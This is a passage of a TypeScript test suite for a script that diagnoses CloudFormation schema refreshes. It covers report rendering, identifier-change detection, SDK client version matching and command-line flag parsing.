      skipped: [],
    });
    expect(md).not.toContain('additions only');
    expect(md).toContain('audit:sdk-attr-coverage:check');
    expect(md).toContain('audit:enrichment-coverage:check');
    expect(md).toContain('enrichResourceAttributes');
    // Normalise whitespace: guidance lines are joined with newlines, so the sentence can wrap
    // anywhere.
    expect(md.replace(/\s+/g, ' ')).not.toMatch(/primaryIdentifier`? (already )?covers/i);
    expect(CHECK_GUIDANCE['audit:sdk-attr-coverage:check'].join(' ')).toContain('primaryIdentifier');
    expect(md).toContain('NOT an answer here');
    expect(md).toContain('CLOUD CONTROL identifier');
    expect(md).toContain('constructAttribute');
    expect(md).toContain('deliberately the least cheap');

    // Compare the whole block, located by position: containment or first-line anchors let it be
    // shortened unnoticed.
    const guidance = CHECK_GUIDANCE['audit:sdk-attr-coverage:check'];
    const fenceEnd = guidance.lastIndexOf('```');
    expect(fenceEnd, 'the sdk-attr guidance no longer carries its command fence').toBeGreaterThan(0);
    const blockStart = fenceEnd + 2;
    const blockEnd = guidance.indexOf('', blockStart);
    expect(
      guidance.slice(blockStart, blockEnd === -1 ? undefined : blockEnd),
      'the refresh guidance and GAP_REMEDY no longer state the same remedy line for line ' +
        '(a line added, dropped or reworded on EITHER side reaches here)'
    ).toEqual(GAP_REMEDY.split('\n'));
  });

  it('names a check it has no guidance for rather than staying silent', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [],
      failedChecks: ['audit:some-new-thing:check'],
      skipped: [],
    });
    expect(md).not.toContain('additions only');
    expect(md).toContain('audit:some-new-thing:check');
    expect(md).toContain('no guidance');
    expect(md, 'the heading went through the wrong guard').not.toContain('rejected');
  });

  it('renders every check the table knows, and every one the workflow runs', () => {
    const workflow = readFileSync(
      join(REPO_ROOT, '.github/workflows/cfn-schema-refresh.yml'),
      'utf8'
    );
    const fromWorkflow = [...workflow.matchAll(/^\s*run_check (\S+)/gm)].map((m) => m[1]!);
    const names = [...new Set([...Object.keys(CHECK_GUIDANCE), ...fromWorkflow])];
    expect(names.length, 'no check names found — this case fences nothing').toBeGreaterThanOrEqual(4);
    expect(
      names.some((n) => n.includes('-')),
      'no hyphenated name in the set — the case cannot see the defect it exists for'
    ).toBe(true);
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [],
      failedChecks: names,
      skipped: [],
    });
    expect(md).not.toContain('rejected');
    for (const name of names) expect(md, `${name} is not named`).toContain(name);
  });

  it('never renders "additions only" over a coverage check that FAILED', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [{ resourceType: 'AWS::Glue::Crawler', properties: ['LineageConfiguration'] }],
      divergences: [],
      failedChecks: ['property-coverage'],
      skipped: [],
    });
    expect(md).not.toContain('additions only');
    expect(md).toContain('property-coverage');
    expect(md).toContain('bogusTolerated');
    expect(md).toContain('NOT covered by');
  });

  it('renders the clean verdict when the coverage check passed', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [],
      failedChecks: [],
      skipped: [],
    });
    expect(md).toContain('additions only');
  });
});

describe('fixtures the report could not read', () => {
  it('never renders "additions only" while a fixture went unaccounted', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [],
      unreadable: ['AWS-Glue-Connection.json'],
      skipped: [],
    });
    expect(md).not.toContain('additions only');
    expect(md).toContain('could not read');
    expect(md).toContain('AWS::Glue::Connection');
    expect(md, 'the filename went through the guard unconverted').not.toContain('rejected');
  });

  it('renders the real directory’s filenames, not a hand-written shape', () => {
    const files = readdirSync(join(REPO_ROOT, 'tests/fixtures/cfn-schemas'))
      .filter((f) => f.endsWith('.json') && !f.startsWith('_'))
      .slice(0, 5);
    expect(files.length, 'no fixtures found — this case checks nothing').toBe(5);
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [],
      unreadable: files,
      skipped: [],
    });
    expect(md).not.toContain('rejected');
    for (const file of files) {
      expect(md).toContain(file.replace(/\.json$/, '').replace(/-/g, '::'));
    }
  });

  it('says nothing about unreadable fixtures when there are none', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [],
      unreadable: [],
      skipped: [],
    });
    expect(md).toContain('additions only');
    expect(md).not.toContain('could not read');
  });
});

describe('comparePrimaryIdentifier (issue 3327)', () => {
  const fx = (pid: unknown): string =>
    JSON.stringify({ resourceType: 'AWS::Sdk::Thing', primaryIdentifier: pid });

  it('reports the flip that the 2026-09-17 refresh rendered as "additions only"', () => {
    expect(comparePrimaryIdentifier(fx(['ApiId']), fx(['Arn']))).toEqual({
      before: ['ApiId'],
      after: ['Arn'],
    });
  });

  it('is order-insensitive, because the capture sorts', () => {
    expect(comparePrimaryIdentifier(fx(['Name', 'Scope']), fx(['Scope', 'Name']))).toBeUndefined();
  });

  it('reports gaining and losing an identifier rather than throwing', () => {
    expect(comparePrimaryIdentifier(fx(undefined), fx(['Id']))).toEqual({
      before: [],
      after: ['Id'],
    });
    expect(comparePrimaryIdentifier(fx(['Id']), fx(undefined))).toEqual({
      before: ['Id'],
      after: [],
    });
  });

  it('says nothing when the identifier is unchanged', () => {
    expect(comparePrimaryIdentifier(fx(['Id']), fx(['Id']))).toBeUndefined();
  });
});

describe('collectFixtureDeltas collects identifier changes (issue 3327 wiring)', () => {
  const fx = (pid: unknown): string =>
    JSON.stringify({
      resourceType: 'AWS::Sdk::Thing',
      properties: ['A'],
      readOnlyProperties: [],
      createOnlyProperties: [],
      ...(pid === undefined ? {} : { primaryIdentifier: pid }),
    });
  const collect = (committed: string, current: string, currentOf?: () => string) =>
    collectFixtureDeltas({
      files: ['AWS-Sdk-Thing.json'],
      committedOf: () => committed,
      currentOf: currentOf ?? (() => current),
      providerFiles: new Map(),
      declared: new Map(),
    });

  it('carries a flip out of the collector, keyed by resource type', () => {
    expect(collect(fx(['ApiId']), fx(['Arn'])).identifierChanges).toEqual([
      { resourceType: 'AWS::Sdk::Thing', before: ['ApiId'], after: ['Arn'] },
    ]);
  });

  it('collects nothing when the identifier held still', () => {
    expect(collect(fx(['ApiId']), fx(['ApiId'])).identifierChanges).toEqual([]);
  });

  it('reads the working-tree fixture ONCE per file, on the path that USED to read twice', () => {
    // `B` is writable, undeclared and removed, so the loop reaches the `sdkUnwiredGone` branch,
    // where a second fixture read could creep in.
    let calls = 0;
    const committed = JSON.stringify({
      resourceType: 'AWS::Sdk::Thing',
      properties: ['A', 'B'],
      readOnlyProperties: [],
      createOnlyProperties: [],
      primaryIdentifier: ['ApiId'],
    });
    const current = JSON.stringify({
      resourceType: 'AWS::Sdk::Thing',
      properties: ['A'],
      readOnlyProperties: [],
      createOnlyProperties: [],
      primaryIdentifier: ['Arn'],
    });
    const result = collect(committed, '', () => {
      calls += 1;
      return current;
    });
    expect(result.sdkUnwiredRemoved.length).toBeGreaterThan(0);
    expect(calls).toBe(1);
  });

  it('counts an unparseable working-tree side as unreadable, and reports NO identifier change', () => {
    const result = collect(fx(['ApiId']), '{ not json');
    expect(result.unreadable).toEqual(['AWS-Sdk-Thing.json']);
    expect(result.identifierChanges).toEqual([]);
  });

  it('does not ESCAPE when the working-tree read fails on a LATER call', () => {
    let calls = 0;
    const currentOf = (): string => {
      calls += 1;
      if (calls > 1) throw new Error('boom on call 2');
      return fx(['Arn']);
    };
    expect(() => collect(fx(['ApiId']), '', currentOf)).not.toThrow();
    expect(calls, 'a second read happened').toBe(1);
  });
});

describe('the changed-identifier decision class (issue 3327)', () => {
  const change = { resourceType: 'AWS::AppSync::GraphQLApi', before: ['ApiId'], after: ['Arn'] };

  it('counts as a decision and renders its own section', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [],
      identifierChanges: [change],
      skipped: [],
    });
    expect(md).not.toContain('additions only');
    expect(md).toContain('1 decision');
    expect(md).toContain('`primaryIdentifier` CHANGED');
    expect(md).toContain('AWS::AppSync::GraphQLApi');
    expect(md).toContain('`ApiId`');
    expect(md).toContain('`Arn`');
  });

  it('counts per TYPE, the unit the other decision classes use', () => {
    expect(countDecisions({ removed: [], divergences: [], identifierChanges: [change] })).toBe(1);
    expect(
      countDecisions({
        removed: [],
        divergences: [],
        identifierChanges: [change, { ...change, resourceType: 'AWS::Sdk::Other' }],
      })
    ).toBe(2);
  });

  it('points the reader at CLOUD CONTROL, not at the SDK provider', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [],
      identifierChanges: [change],
      skipped: [],
    });
    expect(md).toContain('CLOUD CONTROL');
    expect(md).toContain('mints its physical id independently');
  });

  it('is absent, and costs no decision, when no identifier moved', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [],
      identifierChanges: [],
      skipped: [],
    });
    expect(md).not.toContain('`primaryIdentifier` CHANGED');
    expect(countDecisions({ removed: [], divergences: [], identifierChanges: [] })).toBe(0);
  });
});

describe('the read-only additions section', () => {
  it('does not promise a read-only addition is always a no-op', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      readOnlyAddedCount: 3,
      divergences: [],
      skipped: [],
    });
    expect(md).toContain('usually nothing to do');
    expect(md).toContain('sdk-attr-coverage');
  });
});

describe('the unparsed-failure verdict', () => {
  it('never renders "additions only" over a checker that said it failed', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [{ resourceType: 'AWS::S3::Bucket', properties: ['NewThing'] }],
      divergences: [],
      nestedKeyUnparsed: true,
      skipped: [],
    });
    expect(md).not.toContain('additions only');
    expect(md).toContain('could not read');
    expect(md).toContain('audit:nested-key-coverage:check');
    expect(md).toContain('NewThing');
  });

  it('renders the clean verdict when the checker did NOT fail', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [],
      nestedKeyUnparsed: false,
      skipped: [],
    });
    expect(md).toContain('additions only');
  });
});

describe('sdkClientVersions', () => {
  it('pairs each client with ITS OWN installed version', () => {
    const rows = sdkClientVersions('src/provisioning/providers/asg-provider.ts', REPO_ROOT);
    expect(rows.length, 'asg-provider no longer imports two clients').toBeGreaterThan(1);
    for (const { client, version } of rows) {
      expect(client).toMatch(/^@aws-sdk\/client-/);
      const onDisk = JSON.parse(
        readFileSync(join(REPO_ROOT, 'node_modules', client, 'package.json'), 'utf8')
      ).version;
      expect(version, `${client} paired with another client's version`).toBe(onDisk);
    }
  });

  it('pairs correctly when the two clients are at DIFFERENT versions', () => {
    const dir = mkdtempSync(join(tmpdir(), 'cdkd-sdkver-'));
    try {
      const provider = join(dir, 'src/provisioning/providers');
      mkdirSync(provider, { recursive: true });
      writeFileSync(
        join(provider, 'two-client-provider.ts'),
        [
          "import { AlphaClient } from '@aws-sdk/client-alpha';",
          "import { BetaClient } from '@aws-sdk/client-beta';",
          'export const x = [AlphaClient, BetaClient];',
        ].join('\n')
      );
      for (const [name, version] of [
        ['alpha', '3.1.0'],
        ['beta', '3.999.0'],
      ] as const) {
        const pkg = join(dir, 'node_modules/@aws-sdk', `client-${name}`);
        // `dist-types/models` must exist: an installed but typeless package is skipped.
        mkdirSync(join(pkg, 'dist-types/models'), { recursive: true });
        writeFileSync(
          join(pkg, 'package.json'),
          JSON.stringify({ name: `@aws-sdk/client-${name}`, version })
        );
      }
      const rows = sdkClientVersions('src/provisioning/providers/two-client-provider.ts', dir);
      expect(
        new Set(rows.map((r) => r.version)).size,
        'the fixture no longer supplies two DIFFERENT versions'
      ).toBe(2);
      expect(rows).toEqual([
        { client: '@aws-sdk/client-alpha', version: '3.1.0' },
        { client: '@aws-sdk/client-beta', version: '3.999.0' },
      ]);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('returns nothing rather than guessing when the provider is unknown', () => {
    expect(sdkClientVersions(undefined, REPO_ROOT)).toEqual([]);
  });

  it('counts a client only a COMPANION file imports (a split provider, #5835)', () => {
    const dir = mkdtempSync(join(tmpdir(), 'cdkd-sdk-companion-'));
    try {
      const providers = join(dir, 'src/provisioning/providers');
      mkdirSync(join(providers, 'split'), { recursive: true });
      writeFileSync(
        join(providers, 'split-provider.ts'),
        "import { AlphaClient } from '@aws-sdk/client-alpha';\nexport const x = AlphaClient;\n"
      );
      writeFileSync(
        join(providers, 'split/moved.ts'),
        "import { BetaClient } from '@aws-sdk/client-beta';\nexport const y = BetaClient;\n"
      );
      for (const [name, member] of [
        ['alpha', 'AlphaOnlyMember'],
        ['beta', 'BetaOnlyMember'],
      ] as const) {
        const pkg = join(dir, 'node_modules/@aws-sdk', `client-${name}`);
        mkdirSync(join(pkg, 'dist-types/models'), { recursive: true });
        writeFileSync(
          join(pkg, 'package.json'),
          JSON.stringify({ name: `@aws-sdk/client-${name}`, version: '3.1.0' })
        );
        writeFileSync(
          join(pkg, 'dist-types/models/models_0.d.ts'),
          `export interface X { ${member}?: string; }\n`
        );
      }
      const rel = 'src/provisioning/providers/split-provider.ts';
      expect(sdkClientVersions(rel, dir).map((r) => r.client)).toEqual([
        '@aws-sdk/client-alpha',
        '@aws-sdk/client-beta',
      ]);
      const evidence = sdkModelsMember('BetaOnlyMember', rel, dir);
      expect(evidence).toMatchObject({ client: '@aws-sdk/client-beta', modelled: true });
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});

describe('the SDK-lag section', () => {
  const divergence = {
    resourceType: 'AWS::Glue::Connection',
    nestedKey: 'OAuth2Properties.X',
    bucket: 'definition-member-missing',
    detail: '',
  };

  it('scopes every lag row to the type it was computed for', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [divergence, { ...divergence, resourceType: 'AWS::ECS::Service' }],
      skipped: [],
      sdkLag: [
        {
          resourceType: 'AWS::Glue::Connection',
          client: '@aws-sdk/client-glue',
          installed: '3.9.0',
          latest: '3.9.0',
          behind: false,
          matched: true,
        },
      ],
    });
    expect(md).toContain('AWS::Glue::Connection');
    expect(md).toContain('ruled out here');
    expect(md).toContain('UNKNOWN, not ruled out');
  });

  it('keeps the UNKNOWN caveat when EVERY lookup failed', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [divergence],
      skipped: [],
      sdkLag: [],
    });
    expect(md).toContain('Nothing could be read');
    expect(md).toContain('UNKNOWN, not ruled out');
  });

  it('does not attribute a lag verdict to a client that is not the type’s own', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [{ ...divergence, resourceType: 'AWS::Logs::LogGroup' }],
      skipped: [],
      sdkLag: [
        {
          resourceType: 'AWS::Logs::LogGroup',
          client: '@aws-sdk/client-sts',
          installed: '3.0.0',
          latest: '3.0.0',
          behind: false,
          matched: false,
        },
      ],
    });
    expect(md).toContain('may not be the type\u2019s own');
    expect(md).not.toContain('ruled out here');
  });

  it('says "here" for a MATCHED client, however it is named', () => {
    const md = renderDiagnosis({
      removed: [],
      writableAdded: [],
      divergences: [{ ...divergence, resourceType: 'AWS::Events::Rule' }],
      skipped: [],
      sdkLag: [
        {
          resourceType: 'AWS::Events::Rule',
          client: '@aws-sdk/client-eventbridge',
          installed: '3.0.0',
          latest: '3.1.0',
          behind: true,
          matched: true,
        },
      ],
    });
    expect(md).toContain('LIVE here');
    expect(md).not.toContain('may not be');
  });

  it('rejects a version string that is not one', () => {
    expect(sdkVersionLag('@aws-sdk/client-glue', '3.9.0', () => '3.9.1')).toEqual({
      installed: '3.9.0',
      latest: '3.9.1',
      behind: true,
    });
    expect(sdkVersionLag('@aws-sdk/client-glue', '3.9.0', () => '3.9.1\nnpm WARN x')).toBeUndefined();
    expect(sdkVersionLag('@aws-sdk/client-glue', '3.9.0', () => 'not-a-version')).toBeUndefined();
  });
});

describe('clientsForType', () => {
  const rows = [
    { client: '@aws-sdk/client-sts', version: '3.0.0' },
    { client: '@aws-sdk/client-glue', version: '3.1.0' },
  ];

  it('drops the clients a provider imports that do not serve the type', () => {
    expect(clientsForType('AWS::Glue::Connection', rows)).toEqual([
      { client: '@aws-sdk/client-glue', version: '3.1.0', matched: true },
    ]);
  });

  it('matches a service whose client name carries SEPARATORS the type does not', () => {
    const separated = [
      { client: '@aws-sdk/client-ec2', version: '3.1018.0' },
      { client: '@aws-sdk/client-auto-scaling', version: '3.1045.0' },
    ];
    expect(clientsForType('AWS::AutoScaling::AutoScalingGroup', separated)).toEqual([
      { client: '@aws-sdk/client-auto-scaling', version: '3.1045.0', matched: true },
    ]);
    const route53 = [
      { client: '@aws-sdk/client-sts', version: '3.0.0' },
      { client: '@aws-sdk/client-route-53', version: '3.1.0' },
    ];
    expect(clientsForType('AWS::Route53::HostedZone', route53)).toEqual([
      { client: '@aws-sdk/client-route-53', version: '3.1.0', matched: true },
    ]);
  });

  it('falls back to EVERY row rather than to none when nothing matches', () => {
    const hedged = rows.map((r) => ({ ...r, matched: false }));
    expect(clientsForType('AWS::Made::Up', rows)).toEqual(hedged);
    expect(clientsForType('', rows)).toEqual(hedged);
  });

  it('matches the service name EXACTLY, not by prefix', () => {
    const rows = [
      { client: '@aws-sdk/client-s3-control', version: '3.1.0' },
      { client: '@aws-sdk/client-sts', version: '3.0.0' },
    ];
    expect(clientsForType('AWS::S3::Bucket', rows).every((r) => !r.matched)).toBe(true);
  });

  it('does not settle a single client against a type name that did not parse', () => {
    const one = [{ client: '@aws-sdk/client-eventbridge', version: '3.1.0' }];
    expect(clientsForType('', one)).toEqual([
      { client: '@aws-sdk/client-eventbridge', version: '3.1.0', matched: false },
    ]);
  });

  it('settles a SINGLE-client provider even when the name test cannot', () => {
    const one = [{ client: '@aws-sdk/client-eventbridge', version: '3.1.0' }];
    expect(clientsForType('AWS::Events::Rule', one)).toEqual([
      { client: '@aws-sdk/client-eventbridge', version: '3.1.0', matched: true },
    ]);
  });

  it('hedges only where the provider really is ambiguous', () => {
    const ambiguous = [
      { client: '@aws-sdk/client-cloudwatch-logs', version: '3.1.0' },
      { client: '@aws-sdk/client-sts', version: '3.0.0' },
    ];
    expect(clientsForType('AWS::Logs::LogGroup', ambiguous).every((r) => !r.matched)).toBe(true);
  });

  it('agrees with the real tree: at most a handful of types stay ambiguous', () => {
    const map = mapTypesToProviderFiles(
      readProviderRegistrationSource(REPO_ROOT)
    );
    let hedged = 0;
    let settled = 0;
    for (const [type, file] of map) {
      const rows = sdkClientVersions(file, REPO_ROOT);
      if (rows.length === 0) continue;
      if (clientsForType(type, rows)[0]!.matched) settled++;
      else hedged++;
    }
    // Bound `hedged` both ways: `settled + hedged` is constant, so a floor on `settled` cannot
    // fail.
    expect(settled + hedged, 'no type reached a client at all').toBeGreaterThan(100);
    expect(hedged, 'more types went ambiguous than the measurement found').toBeLessThanOrEqual(6);
    expect(hedged, 'nothing hedges any more — the flag stopped discriminating').toBeGreaterThan(0);
  });
});

describe('buildSdkLag', () => {
  it('emits no row for a type that resolves to no client at all', () => {
    const rows = buildSdkLag(
      [{ resourceType: 'AWS::Glue::Connection', bucket: 'definition-member-missing' }],
      () => [],
      () => {
        throw new Error('no client means no version lookup may be attempted');
      }
    );
    expect(rows).toEqual([]);
  });

  it('never asks anything for an array-vs-wrapper (no SDK bump changes a wrapper)', () => {
    expect(
      buildSdkLag(
        [{ resourceType: 'AWS::CloudFront::Distribution', bucket: 'array-vs-wrapper' }],
        () => [{ client: '@aws-sdk/client-cloudfront', version: '3.0.0' }],
        () => {
          throw new Error('an array-vs-wrapper must not trigger a version lookup');
        }
      )
    ).toEqual([]);
  });

  const glue = { resourceType: 'AWS::Glue::Connection', bucket: 'definition-member-missing' };
  const clientsFor = () => [
    { client: '@aws-sdk/client-sts', version: '3.0.0' },
    { client: '@aws-sdk/client-glue', version: '3.1.0' },
  ];
  const lag = (client: string, installed: string) => ({
    installed,
    latest: '9.9.9',
    behind: true,
  });

  it('narrows to the type’s own client, so an unrelated import is not reported', () => {
    expect(buildSdkLag([glue], clientsFor, lag)).toEqual([
      {
        resourceType: 'AWS::Glue::Connection',
        client: '@aws-sdk/client-glue',
        matched: true,
        installed: '3.1.0',
        latest: '9.9.9',
        behind: true,
      },
    ]);
  });

  it('carries a HEDGED flag through, so the renderer never has to re-derive it', () => {
    const ambiguous = () => [
      { client: '@aws-sdk/client-cloudwatch-logs', version: '3.1.0' },
      { client: '@aws-sdk/client-sts', version: '3.0.0' },
    ];
    const rows = buildSdkLag(
      [{ resourceType: 'AWS::Logs::LogGroup', bucket: 'definition-member-missing' }],
      ambiguous,
      lag
    );
    expect(rows.length).toBe(2);
    expect(rows.every((r) => r.matched === false)).toBe(true);
  });

  it('emits ONE row per (type, client) however many divergences land on it', () => {
    expect(buildSdkLag([glue, glue, glue], clientsFor, lag)).toHaveLength(1);
  });

  it('asks each client at most once', () => {
    const asked: string[] = [];
    buildSdkLag(
      [glue, { resourceType: 'AWS::Glue::Crawler', bucket: 'definition-member-missing' }],
      clientsFor,
      (client, installed) => {
        asked.push(client);
        return { installed, latest: '9.9.9', behind: true };
      }
    );
    expect(asked).toEqual(['@aws-sdk/client-glue']);
  });

  it('drops a client whose lag could not be read, rather than inventing a row', () => {
    expect(buildSdkLag([glue], clientsFor, () => undefined)).toEqual([]);
  });
});

describe('the script end to end', () => {
  // No log here has a non-case divergence, so `npm view` never runs and these cases stay offline.
  const SCRIPT = join(REPO_ROOT, 'scripts/diagnose-schema-refresh.mjs');
  const run = (log: string, rc?: string, extra: string[] = []): string => {
    const dir = mkdtempSync(join(tmpdir(), 'cdkd-diagnose-'));
    try {
      const path = join(dir, 'nested-key.log');
      writeFileSync(path, log);
      const args = [SCRIPT, '--nested-key-log', path];
      if (rc !== undefined) args.push('--nested-key-rc', rc);
      args.push(...extra);
      return execFileSync('node', args, { encoding: 'utf8' });
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  };

  it('reports a clean refresh as clean', () => {
    const md = run('nested-key-coverage: OK — 0 divergences\n');
    expect(md).toContain('Nothing in this refresh needs a decision');
  }, 60_000);

  it('carries an unreadable checker failure all the way to the body', () => {
    const md = run(
      'nested-key-coverage: FAIL — stale NESTED_KEY_ALLOW_LIST entr(ies) match no audited key\n'
    );
    expect(md).toContain('could not read');
    expect(md).not.toContain('Nothing in this refresh needs a decision — additions only');
  }, 60_000);

  it('treats an UNREADABLE exit code as a failure, not as success', () => {
    for (const unreadable of ['not-a-number', '', ' ']) {
      expect(run('', unreadable), `read as success: ${JSON.stringify(unreadable)}`).toContain(
        'could not read'
      );
    }
    expect(run('')).toContain('Nothing in this refresh needs a decision');
  }, 60_000);

  it('carries --failed-checks from the command line into the body', () => {
    const md = run('nested-key-coverage: OK — 0 divergences\n', undefined, [
      '--failed-checks',
      'property-coverage,audit:sdk-attr-coverage:check',
    ]);
    expect(md).not.toContain('Nothing in this refresh needs a decision');
    expect(md).toContain('property-coverage');
    expect(md).toContain('audit:sdk-attr-coverage:check');
  }, 60_000);

  it('treats an EMPTY --failed-checks as nothing failed', () => {
    const md = run('nested-key-coverage: OK — 0 divergences\n', undefined, [
      '--failed-checks',
      '',
    ]);
    expect(md).toContain('Nothing in this refresh needs a decision');
  }, 60_000);

  it('refuses a --failed-checks given with NO value', () => {
    const md = run('nested-key-coverage: OK — 0 divergences\n', undefined, ['--failed-checks']);
    expect(md).not.toContain('Nothing in this refresh needs a decision');
    expect(md).toContain('--failed-checks was given with no value');
  }, 60_000);

  it('refuses a log path that does not exist', () => {
    const md = run('nested-key-coverage: OK — 0 divergences\n', undefined, [
      '--skipped-log',
      '/no/such/path.log',
    ]);
    expect(md).toContain('which does not exist');
    expect(md).not.toContain('Nothing in this refresh needs a decision');
  }, 60_000);

  it('refuses a flag consumed as another flag’s value', () => {
    const md = run('nested-key-coverage: OK — 0 divergences\n', undefined, [
      '--failed-checks',
      '--skipped-log',
      '/dev/null',
    ]);
    expect(md).toContain('--failed-checks was given with no value');
    expect(md).not.toContain('no guidance');
  }, 60_000);

  it('reads the --flag=value spelling too, in every reader', () => {
    const list = run('nested-key-coverage: OK — 0 divergences\n', undefined, [
      '--failed-checks=property-coverage',
    ]);
    expect(list).toContain('property-coverage');
    expect(list).not.toContain('Nothing in this refresh needs a decision');

    const status = run('', undefined, ['--nested-key-rc=2']);
    expect(status).toContain('could not read');

    const path = run('nested-key-coverage: OK — 0 divergences\n', undefined, [
      '--skipped-log=/no/such/path.log',
    ]);
    expect(path).toContain('which does not exist');
  }, 60_000);

  it('refuses a SINGLE-dash token where a value was expected', () => {
    const md = run('nested-key-coverage: OK — 0 divergences\n', undefined, [
      '--failed-checks',
      '-property-coverage',
    ]);
    expect(md).toContain('unrecognized flag');
    expect(md).not.toContain('#### ');
  }, 60_000);

  it('refuses a dash-leading value in the GLUED spelling too', () => {
    for (const spelling of ['--failed-checks=-property-coverage', '--failed-checks=--skipped-log']) {
      const md = run('nested-key-coverage: OK — 0 divergences\n', undefined, [spelling]);
      expect(md, `accepted ${spelling}`).toContain('was given with no value');
      expect(md).not.toContain('no guidance');
    }
    const spaced = run('nested-key-coverage: OK — 0 divergences\n', undefined, [
      '--failed-checks',
      '-property-coverage',
    ]);
    expect(spaced).toContain('unrecognized flag');
    expect(spaced).not.toContain('no guidance');
  }, 60_000);

  it('does not answer a check name inherited from Object.prototype', () => {
    const md = run('nested-key-coverage: OK — 0 divergences\n', undefined, [
      '--failed-checks',
      'constructor',
    ]);
    expect(md).toContain('constructor');
    expect(md).toContain('no guidance');
    expect(md).not.toContain('failed to run');
  }, 60_000);

  it('renders the "Not refreshed" section from a POPULATED skipped log', () => {
    const dir = mkdtempSync(join(tmpdir(), 'cdkd-skipped-'));
    try {
      const log = join(dir, 'skipped.log');
      writeFileSync(
        log,
        [
          'No entry in the public bundle for these registered types:',
          '  AWS::BedrockAgentCore::Browser',
          '  AWS::BedrockAgentCore::CodeInterpreter',
          'some trailing prose',
        ].join('\n')
      );
      const md = run('nested-key-coverage: OK — 0 divergences\n', undefined, [
        '--skipped-log',
        log,
      ]);
      expect(md).toContain('Not refreshed');
      const bullets = md
        .split('\n')
        .filter((l) => l.startsWith('- '))
        .join('\n');
      // Assert the exact bullets: renderName masks non-type lines, so a `not.toContain` on their
      // words cannot fail.
      expect(bullets.split('\n')).toEqual([
        '- `AWS::BedrockAgentCore::Browser`',
        '- `AWS::BedrockAgentCore::CodeInterpreter`',
      ]);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  }, 60_000);

  it('refuses a log path that is a DIRECTORY, naming the cause', () => {
    const md = run('nested-key-coverage: OK — 0 divergences\n', undefined, [
      '--skipped-log',
      tmpdir(),
    ]);
    expect(md).toContain('which is a directory');
  }, 60_000);

  it('refuses an unrecognised flag instead of rendering a clean verdict', () => {
    for (const bad of [
      '--property-coverage-rc',
      '--failed-check',
      '-failed-checks',
      'failed-checks',
    ]) {
      const md = run('nested-key-coverage: OK — 0 divergences\n', undefined, [bad, 'x']);
      expect(md, `accepted ${bad}`).toContain('unrecognized flag');
      expect(md).not.toContain('Nothing in this refresh needs a decision');
    }
  }, 60_000);

  it('accepts the documented flags in both the space and glued spellings', () => {
    const md = run('nested-key-coverage: OK — 0 divergences\n', undefined, [
      '--failed-checks=property-coverage',
      '--skipped-log',
      '/dev/null',
    ]);
    expect(md).not.toContain('unrecognized flag');
  }, 60_000);

  it('refuses a flag given more than once, in every spelling', () => {
    for (const argv of [
      ['--nested-key-rc', '0', '--nested-key-rc', '3'],
      ['--nested-key-rc=0', '--nested-key-rc=3'],
      ['--nested-key-rc', '0', '--nested-key-rc=3'],
    ]) {
      const md = run('nested-key-coverage: OK — 0 divergences\n', undefined, argv);
      expect(md, `accepted ${argv.join(' ')}`).toContain('given more than once');
      expect(md).not.toContain('Nothing in this refresh needs a decision');
    }
  }, 60_000);
});

describe('collectFixtureDeltas', () => {
  const base = {
    providerFiles: new Map([['AWS::Glue::Connection', 'src/provisioning/providers/glue-provider.ts']]),
    declared: new Map([['AWS::Glue::Connection', new Set(['OldProp'])]]),
    declarationCandidates: () => [],
    sdkEvidence: () => undefined,
  };
  const fixture = (props: string[], readOnly: string[] = [], createOnly: string[] = []) =>
    JSON.stringify({
      resourceType: 'AWS::Glue::Connection',
      properties: props,
      readOnlyProperties: readOnly,
      createOnlyProperties: createOnly,
    });

  it('COUNTS a fixture whose comparison threw, rather than skipping it', () => {
    const out = collectFixtureDeltas({
      ...base,
      files: ['broken.json'],
      committedOf: () => '{ not json',
      currentOf: () => fixture(['A']),
    });
    expect(out.unreadable).toEqual(['broken.json']);
    expect(out.removed).toEqual([]);
    expect(out.writableAdded).toEqual([]);
  });

  it('COUNTS a fixture whose committed side could not be READ', () => {
    let readCurrent = 0;
    const out = collectFixtureDeltas({
      ...base,
      files: ['AWS-Glue-Connection.json'],
      committedOf: () => UNREADABLE,
      currentOf: () => {
        readCurrent += 1;
        return fixture(['A']);
      },
    });
    expect(out.unreadable).toEqual(['AWS-Glue-Connection.json']);
    expect(readCurrent, 'the sentinel fell through to the comparison').toBe(0);
  });

  it('reads committed fixtures from real git: path-not-in-HEAD is new, the rest are unreadable', () => {
    const dir = mkdtempSync(join(tmpdir(), 'cdkd-git-'));
    try {
      execFileSync('git', ['init', '-q', dir]);
      expect(committedVersions(['seed.json'], dir).get('seed.json')).toBe(UNREADABLE);

      writeFileSync(join(dir, 'seed.json'), '{"a":1}\n');
      writeFileSync(join(dir, 'other.json'), 'ünïcode\n');
      execFileSync('git', ['-C', dir, 'add', '.']);
      execFileSync('git', ['-C', dir, '-c', 'user.email=t@e', '-c', 'user.name=t', 'commit', '-qm', 's']);
      const got = committedVersions(['seed.json', 'nope.json', 'other.json'], dir);
      expect(got.get('seed.json')).toBe('{"a":1}\n');
      expect(got.get('nope.json')).toBeUndefined();
      // Multi-byte content: the batch output is framed by byte size, not character count.
      expect(got.get('other.json')).toBe('ünïcode\n');
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

